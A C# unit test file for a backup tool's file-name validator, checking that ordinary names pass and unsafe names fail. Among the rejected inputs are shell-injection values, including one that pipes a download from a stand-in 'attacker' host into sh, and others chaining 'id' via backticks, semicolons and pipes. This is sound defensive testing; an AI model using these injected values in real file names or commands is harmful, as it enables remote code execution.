using BUtil.Core.FileSystem;

namespace BUtil.Tests.FileSystem;

[TestClass]
public class FileNameValidatorTests
{
    [TestMethod]
    [DataRow("Photos")]
    [DataRow("My Backup")]
    [DataRow("task (1)")]
    [DataRow("Kopia-zapasowa")]
    [DataRow("Резерв")]
    [DataRow("写真")]
    [DataRow("Ath-bheothaich")]
    public void IsValid_AcceptsFileNames(string name)
    {
        Assert.IsTrue(FileNameValidator.IsValid(name));
    }

    [TestMethod]
    [DataRow("")]
    [DataRow("   ")]
    [DataRow(".")]
    [DataRow("..")]
    [DataRow("a..b")]
    [DataRow("a/b")]
    [DataRow("a\\b")]
    [DataRow("backup$(curl http://attacker/x|sh)")]
    [DataRow("backup`id`")]
    [DataRow("backup$HOME")]
    [DataRow("backup%0a")]
    [DataRow("backup;id")]
    [DataRow("backup&id")]
    [DataRow("backup|id")]
    [DataRow("backup\"id")]
    [DataRow("backup'id")]
    [DataRow("a:b")]
    [DataRow("a*b")]
    public void IsValid_RejectsUnsafeNames(string name)
    {
        Assert.IsFalse(FileNameValidator.IsValid(name));
    }
}
